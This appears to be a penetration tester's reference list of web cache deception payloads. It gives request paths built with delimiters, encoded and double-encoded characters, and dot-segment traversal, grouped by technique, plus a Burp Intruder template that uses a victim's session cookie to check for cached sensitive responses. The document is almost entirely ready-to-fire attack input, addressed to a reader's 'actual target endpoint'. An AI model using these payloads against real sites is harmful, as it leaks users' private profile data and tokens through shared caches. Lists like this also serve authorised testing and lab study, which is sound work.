# WCD Payload Examples

A ready reference of payloads for each attack type.  
Replace `/profile`, `/api/user`, etc. with your actual target endpoint.

---

## Path Mapping Payloads

```
/api/user/123/wcd.css
/api/user/123/wcd.js
/api/user/123/wcd.ico
/api/user/123/anything.png
/account/settings/wcd.js
/dashboard/wcd.css
```

---

## Delimiter Payloads — Semicolon

```
/profile;wcd.css
/profile;wcd.js
/profile;wcd.ico
/profile;anything.png
/api/user;wcd.js
/account/settings;wcd.css
```

---

## Delimiter Payloads — Encoded Characters

```
# Encoded # (useful when browser strips raw #)
/profile%23wcd.css
/profile%23wcd.js

# Encoded ? (cache applies rule before decoding, then forwards decoded to origin)
/profile%3fwcd.css
/myaccount%3fwcd.js

# Encoded null byte
/profile%00wcd.css
/profile%00wcd.js

# Encoded newline
/profile%0awcd.css

# Encoded tab
/profile%09wcd.js

# Encoded &
/profile%26wcd.css

# Encoded =
/profile%3dwcd.js
```

---

## Delimiter Payloads — Other Characters

```
# Dot (Ruby on Rails)
/profile.ico
/profile.exe
/settings.ico

# @ sign
/profile@wcd.css
/profile%40wcd.css

# Pipe
/profile%7cwcd.css

# Backtick
/profile%60wcd.css

# Colon
/profile:wcd.css
/profile%3awcd.css

# Comma
/profile,wcd.css
/profile%2cwcd.css

# Tilde
/profile~wcd.css
```

---

## Normalization Payloads — Origin Resolves (Scenario A)

Target: Origin decodes `%2f` and resolves `..`, cache doesn't.

```
/assets/..%2fprofile
/static/..%2fprofile
/images/..%2fapi/user
/js/..%2faccount/settings
/css/..%2fdashboard
/assets/..%2fapi/orders/123
```

---

## Normalization Payloads — Cache Resolves (Scenario B)

Target: Cache resolves encoded traversal, origin doesn't (needs delimiter too).

```
/profile;%2f%2e%2e%2fassets
/profile;%2f%2e%2e%2fstatic
/account/settings;%2f%2e%2e%2fjs
/api/user;%2f%2e%2e%2fcss
/dashboard;%2f%2e%2e%2fimages
```

---

## Filename Rule Payloads

```
# Cache normalizes, origin doesn't (with delimiter)
/profile;%2f%2e%2e%2frobots.txt
/profile;%2f%2e%2e%2ffavicon.ico
/profile;%2f%2e%2e%2findex.html
/profile;%2f%2e%2e%2fsitemap.xml
/api/user;%2f%2e%2e%2frobots.txt

# Without delimiter (test if cache normalizes path)
/profile%2f%2e%2e%2frobots.txt
/profile%2f%2e%2e%2ffavicon.ico
```

---

## Chained Payloads (Delimiter + Normalization)

```
/profile;%2f%2e%2e%2fassets/wcd.css
/account%23%2f%2e%2e%2fstatic/wcd.js
/api/user%00%2f%2e%2e%2fpublic/wcd.css
```

---

## Double-Encoded Variants

```
/profile%253fwcd.css      # double-encoded ?
/profile%2523wcd.css      # double-encoded #
/profile%253bwcd.js       # double-encoded ;
/profile%2500wcd.css      # double-encoded null
```

---

## Burp Intruder Template

Base request:
```
GET /profile§§wcd.css HTTP/1.1
Host: target.com
Cookie: session=<victim-session>
```

Payload position: between `/profile` and `wcd.css`  
Payload list: delimiter-list.txt  
**Disable URL encoding** under Payload Encoding  

Look for responses where:
- Body contains sensitive data (profile info, tokens, etc.)
- Second request shows `X-Cache: hit`
